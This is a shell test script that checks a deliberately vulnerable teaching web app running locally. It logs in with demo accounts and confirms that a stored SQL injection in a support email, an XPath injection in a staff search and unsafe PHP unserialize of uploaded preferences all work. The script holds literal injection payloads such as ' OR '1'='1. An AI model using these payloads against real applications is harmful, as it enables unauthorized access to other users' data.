#!/bin/sh
# Non-privileged external client checks for two standalone teaching mechanisms.
# Requires G3.5 PASS before running as part of formal acceptance.
set -eu
BASE_URL="${BASE_URL:-http://127.0.0.1:18080}"
ADMIN_COOKIES="$(mktemp)"
CUSTOMER_COOKIES="$(mktemp)"
BACKUP="$(mktemp --suffix=.prefs)"
trap 'rm -f "$ADMIN_COOKIES" "$CUSTOMER_COOKIES" "$BACKUP"' EXIT HUP INT TERM

echo 'Verify authenticated staff and customer sessions over HTTP'
admin_status="$(curl -sS -o /dev/null -w '%{http_code}' --cookie-jar "$ADMIN_COOKIES" \
  --data-urlencode 'username=manager' --data-urlencode 'password=catalog-demo-74' \
  "$BASE_URL/admin/login.php")"
test "$admin_status" = 302
customer_status="$(curl -sS -o /dev/null -w '%{http_code}' --cookie-jar "$CUSTOMER_COOKIES" \
  --data-urlencode 'email=taylor@example.test' --data-urlencode 'password=northstar2026' \
  "$BASE_URL/account/login.php")"
test "$customer_status" = 302

echo 'Verify stored support email is interpreted by a later staff lookup'
normal_status="$(curl -sS -o /dev/null -w '%{http_code}' \
  --data-urlencode 'email=nobody@example.test' \
  --data-urlencode 'subject=Ordinary support lookup comparison' \
  --data-urlencode 'message=Testing unmatched customer association' "$BASE_URL/support.php")"
test "$normal_status" = 302
injection_status="$(curl -sS -o /dev/null -w '%{http_code}' \
  --data-urlencode "email=unknown@example.test' OR '1'='1" \
  --data-urlencode 'subject=Stored email association check' \
  --data-urlencode 'message=Testing customer association' "$BASE_URL/support.php")"
test "$injection_status" = 302
support_html="$(curl --fail --silent --show-error --cookie "$ADMIN_COOKIES" "$BASE_URL/admin/support-queue.php")"
printf '%s' "$support_html" | grep -Fq 'Ordinary support lookup comparison'
printf '%s' "$support_html" | grep -Fq 'Stored email association check'
# Extract the card for each request before checking the linked identity.
normal_card="$(printf '%s' "$support_html" | sed -n '/Ordinary support lookup comparison/,/<\/article>/p')"
injected_card="$(printf '%s' "$support_html" | sed -n '/Stored email association check/,/<\/article>/p')"
printf '%s' "$normal_card" | grep -Fq 'Linked customer: No matching account'
printf '%s' "$injected_card" | grep -Fq 'Linked customer: Taylor Reed'

echo 'Verify normal and injected staff-directory XPath query results'
normal_staff="$(curl --fail --silent --show-error --get --cookie "$ADMIN_COOKIES" \
  --data-urlencode 'q=Avery Chen' "$BASE_URL/admin/staff-directory.php")"
printf '%s' "$normal_staff" | grep -Fq '1 contacts'
printf '%s' "$normal_staff" | grep -Fq 'Avery Chen'
xpath_staff="$(curl --fail --silent --show-error --get --cookie "$ADMIN_COOKIES" \
  --data-urlencode "q=' or '1'='1" "$BASE_URL/admin/staff-directory.php")"
printf '%s' "$xpath_staff" | grep -Fq '3 contacts'
for person in 'Avery Chen' 'Morgan Lee' 'Riley Park'; do
    printf '%s' "$xpath_staff" | grep -Fq "$person"
done

echo 'Verify unserialize alters dashboard state through the real restore form'
php -r 'class DashboardPreferences {public $theme; public $widgets;} $p = new DashboardPreferences; $p->theme = "contrast"; $p->widgets = ["orders", "internal-audit"]; echo serialize($p);' > "$BACKUP"
restore_html="$(curl --fail --silent --show-error \
  --cookie "$CUSTOMER_COOKIES" --cookie-jar "$CUSTOMER_COOKIES" \
  --form "backup_file=@$BACKUP;filename=preferences.prefs" "$BASE_URL/account/preferences.php")"
printf '%s' "$restore_html" | grep -Fq 'Preferences restored from a serialized backup.'
printf '%s' "$restore_html" | grep -Fq 'Current theme:</strong> contrast'
printf '%s' "$restore_html" | grep -Fq 'orders, internal-audit'

echo 'Verify safe JSON restore cannot apply the same unapproved state'
json_file="$(mktemp --suffix=.json)"
trap 'rm -f "$ADMIN_COOKIES" "$CUSTOMER_COOKIES" "$BACKUP" "$json_file"' EXIT HUP INT TERM
printf '%s\n' '{"theme":"contrast","widgets":["orders","internal-audit"]}' > "$json_file"
json_status="$(curl -sS -o /dev/null -w '%{http_code}' --cookie "$CUSTOMER_COOKIES" \
  --form "backup_file=@$json_file;filename=preferences.json" "$BASE_URL/account/preferences.php")"
test "$json_status" = 400
echo 'Second-order SQL, XPath and unsafe preference restore are externally observable.'
